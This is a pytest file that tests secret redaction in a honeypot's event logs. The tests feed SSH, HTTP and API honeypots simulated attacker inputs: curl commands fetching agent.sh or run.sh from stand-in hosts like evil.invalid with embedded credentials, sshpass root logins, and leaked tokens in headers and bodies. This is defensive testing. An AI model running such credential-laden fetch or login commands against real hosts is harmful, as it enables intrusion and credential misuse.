"""Tests proving secrets never reach logs/events.jsonl across all attack vectors."""

from __future__ import annotations

from pathlib import Path

import asyncssh
import pytest
from fastapi.testclient import TestClient

from collector.sanitizer import redact_event, redact_secrets_in_text
from collector.schema import SentinelEvent, ServiceName
from config import SentinelSettings
from honeypots.common import HoneypotEventLogger
from honeypots.fake_api import create_fake_api_app
from honeypots.http_login import create_http_login_app
from honeypots.ssh_honeypot import start_ssh_honeypot


@pytest.mark.anyio
async def test_no_secrets_leak_into_events_jsonl_from_any_vector(tmp_path: Path) -> None:
    """Verify secrets in SSH commands, URLs, query strings, headers, and JSON bodies are redacted."""
    log_path = tmp_path / "logs" / "events.jsonl"
    settings = SentinelSettings(
        _env_file=None,
        logs_dir=tmp_path / "logs",
        ssh_honeypot_port=22223,
        ssh_session_timeout_seconds=10,
    )
    logger = HoneypotEventLogger(log_path=log_path)

    http_client = TestClient(create_http_login_app(settings, logger))
    api_client = TestClient(create_fake_api_app(settings, logger))
    ssh_server = await start_ssh_honeypot(settings, logger)

    secrets = [
        "SSH_URL_PASS_101",
        "SSH_FLAG_PASS_202",
        "SSH_BEARER_TOK_303",
        "SSH_ENV_KEY_404",
        "URL_PATH_SECRET_505",
        "QUERY_COMPOUND_SECRET_606",
        "QUERY_EMBEDDED_URL_PW_707",
        "HEADER_X_API_KEY_808",
        "HEADER_COOKIE_SECRET_909",
        "HEADER_PROXY_AUTH_111",
        "JSON_NESTED_DICT_SECRET_212",
        "JSON_NESTED_LIST_SECRET_313",
        "JSON_NO_CONTENT_TYPE_414",
        "FORM_BODY_PASSWORD_515",
    ]

    decoy = settings.dummy_accounts[0]

    try:
        # 1. SSH commands containing URL userinfo, flags, Bearer tokens, and inline env vars
        async with asyncssh.connect(
            "127.0.0.1",
            port=settings.ssh_honeypot_port,
            username=decoy.username,
            password=decoy.password,
            known_hosts=None,
        ) as conn:
            await conn.run(f"curl https://deploy:{secrets[0]}@evil.invalid/agent.sh")
            await conn.run(f"sshpass -p {secrets[1]} ssh root@10.0.0.5")
            await conn.run(f'curl -H "Authorization: Bearer {secrets[2]}" http://evil.invalid/')
            await conn.run(f"export AWS_SECRET_KEY={secrets[3]} && whoami")

        # 2. URL path secrets (including URL-encoded token)
        api_client.get(f"/api/v1/token={secrets[4]}")
        http_client.get(f"/reset/Bearer%20{secrets[4]}")

        # 3. Query strings (compound secret key + URL password inside query param)
        api_client.get("/api/v1/users", params={"client_secret": secrets[5]})
        http_client.get(
            "/login",
            params={"next": f"https://admin:{secrets[6]}@internal.invalid/dashboard"},
        )

        # 4. Headers (X-API-Key, Cookie, Proxy-Authorization, User-Agent Bearer)
        api_client.get(
            "/api/v1/users",
            headers={
                "X-API-Key": secrets[7],
                "Cookie": f"session={secrets[8]}",
                "Proxy-Authorization": f"Basic {secrets[9]}",
                "User-Agent": f"CustomAgent Bearer {secrets[7]}",
            },
        )

        # 5. JSON bodies (nested dict, nested list, and JSON sent as text/plain)
        api_client.post(
            "/api/v1/users",
            json={"auth": {"client_secret": secrets[10]}},
        )
        api_client.post(
            "/api/v1/users",
            json={"items": [{"x_api_key": secrets[11]}]},
        )
        api_client.post(
            "/api/v1/auth",
            content=f'{{"username":"bot","api_secret":"{secrets[12]}"}}',
            headers={"Content-Type": "text/plain"},
        )

        # 6. Form login body
        http_client.post(
            "/login",
            data={"username": "admin", "password": secrets[13]},
        )
    finally:
        ssh_server.close()
        await ssh_server.wait_closed()

    log_contents = log_path.read_text(encoding="utf-8")
    for secret in secrets:
        assert secret not in log_contents, f"Plaintext secret leaked to log: {secret}"
    assert decoy.password not in log_contents


def test_collector_second_pass_redact_event_scrubs_legacy_leaks() -> None:
    """Collector second-pass redaction catches secrets even if pre-existing logs leaked them."""
    leaked_event = SentinelEvent(
        source_ip="127.0.0.1",
        service=ServiceName.SSH,
        event_type="ssh_command_input",
        session_id="ssh-legacy-1",
        raw_input="curl https://u:LegacyLeak99@bad.invalid --token TokLeak88",
        metadata={"target_url": "https://u:LegacyLeak99@bad.invalid", "password": "MetaLeak77"},
    )

    cleaned, changed = redact_event(leaked_event)
    assert changed is True
    dumped = cleaned.model_dump_json()
    assert "LegacyLeak99" not in dumped
    assert "TokLeak88" not in dumped
    assert "MetaLeak77" not in dumped
    assert "[REDACTED len=" in cleaned.raw_input


def test_redaction_is_idempotent_across_passes() -> None:
    """Re-running redaction on already redacted strings must not double-redact."""
    samples = [
        "POST /login | body=username=admin&password=MySecretValue123",
        "GET /api/v1/users?client_secret=QueryVal456",
        "curl https://deploy:UrlSecret789@evil.invalid/run.sh --token TokVal",
        "Authorization: Bearer HeaderTok999",
    ]
    for sample in samples:
        once = redact_secrets_in_text(sample)
        twice = redact_secrets_in_text(once)
        assert once == twice
        assert once.count("[REDACTED len=") == 1 or "curl " in sample
